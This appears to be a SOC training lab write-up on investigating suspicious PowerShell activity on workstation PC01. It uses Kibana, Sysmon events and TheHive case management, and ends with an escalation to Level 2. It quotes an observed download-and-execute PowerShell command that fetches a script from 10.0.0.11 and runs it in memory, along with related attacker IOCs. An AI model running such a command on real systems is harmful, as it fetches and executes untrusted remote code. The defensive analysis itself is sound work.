# SOC Analyst Lab – Suspicious PowerShell Activity Investigation

## Overview
In this lab, I investigated suspicious PowerShell activity using ELK (Kibana) and documented the findings in TheHive.

The investigation showed that a Windows workstation downloaded and executed remote PowerShell scripts, which may indicate malicious activity.

## Tools Used
- ELK / Kibana
- TheHive
- Windows Event Logs
- Sysmon

## Investigation Steps

### 1. Access Kibana
- Opened Firefox and visited `http://localhost:5601`.
- Opened **Discover**.
- Selected the `syntrix` index pattern.
- Set the time range to include November 2025 events.

### 2. Analyze PowerShell Events

Used the following query to find PowerShell Script Block Logging events:

winlog.channel:"Microsoft-Windows-PowerShell/Operational" AND winlog.event_id:4104

Found suspicious PowerShell activity executed on **PC01** under the user `sarah`.

Observed command:

IEX(New-Object Net.WebClient).DownloadString('http://10.0.0.11/haha.ps1')

This command downloads a PowerShell script from a remote host and executes it directly in memory.

Also observed:
- Hidden PowerShell execution.
- Base64-encoded commands.
- Additional scripts downloaded and executed in memory.

### 3. Analyze Sysmon Events

**Process Creation – Event ID 1**

winlog.channel:"Microsoft-Windows-Sysmon/Operational" AND winlog.event_id:1

Confirmed that `powershell.exe` was launched on PC01 under the user `sarah`.

**Network Connection – Event ID 3**

winlog.channel:"Microsoft-Windows-Sysmon/Operational" AND winlog.event_id:3


Observed connections from PC01 to `10.0.0.11` over ports:

- 80
- 8080
- 4444

### 4. Create a Case in TheHive

Created a new case with the following details:

- **Title:** Suspicious PowerShell Activity Triggering Remote Script Execution
- **Severity:** High
- **TLP:** Amber
- **PAP:** Amber

Added relevant tags:
`powershell`, `scriptblock-logging`, `encoded-command`, `remote-script-execution`, `living-off-the-land`

### 5. Add Observables

Added the following investigation evidence to TheHive:

| Type | Value |
|---|---|
| IP Address | 10.0.0.11 |
| Hostname | PC01 |
| User | sarah |
| URL | http://10.0.0.11/haha.ps1 |
| URL | http://10.0.0.11:8080/nj6VXD4hquF64Q/Z2oecggFq |
| Filename | haha.ps1 |
| Command | PowerShell download and execution command |
| Network Ports | 80, 8080, 4444 |

Marked relevant items as IOCs and added descriptions and tags.

### 6. Add MITRE ATT&CK Techniques (TTPs)

Added the following techniques to the case:

| Technique ID | Technique | Purpose |
|---|---|---|
| T1059.001 | PowerShell | Script execution |
| T1027 | Obfuscated Files or Information | Encoded and hidden commands |
| T1570 | Lateral Tool Transfer | Script transfer from another host |

### 7. Create Investigation Tasks

Created two tasks and assigned them to an SOC Level 2 analyst:

**Task 1: Host and User Context Review**

Review the suspected host `10.0.0.11` and user account `sarah` to identify possible compromise or misuse.

**Task 2: Script and Payload Retrieval**

Review the downloaded PowerShell scripts and analyze their contents to understand their purpose.

### 8. Escalate the Case

Changed the case owner to an SOC Level 2 analyst for further investigation.

## Conclusion

The investigation identified highly suspicious PowerShell activity on PC01. The logs showed remote script downloads, encoded commands, in-memory execution, and network connections to a suspected attacker-controlled host.

All findings were documented in TheHive, including observables, IOCs, MITRE ATT&CK techniques, and investigation tasks. The case was escalated to SOC Level 2 for deeper analysis.

## Skills Learned
- ELK log analysis
- PowerShell event investigation
- Sysmon event analysis
- Identifying suspicious script execution
- TheHive case management
- Adding observables and IOCs
- MITRE ATT&CK mapping
- SOC Level 2 escalation
